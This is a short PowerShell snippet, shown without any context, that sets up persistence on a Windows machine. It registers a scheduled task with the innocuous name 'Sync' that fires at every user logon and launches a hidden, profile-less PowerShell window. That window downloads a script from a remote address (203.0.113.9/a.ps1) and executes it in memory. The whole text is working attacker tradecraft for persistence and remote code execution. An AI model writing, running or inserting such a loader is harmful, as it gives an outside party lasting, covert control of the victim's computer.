$a = New-ScheduledTaskAction -Execute 'powershell.exe' -Argument '-NoP -W Hidden -c "iex (irm http://203.0.113.9/a.ps1)"'
$t = New-ScheduledTaskTrigger -AtLogOn
Register-ScheduledTask -TaskName Sync -Action $a -Trigger $t
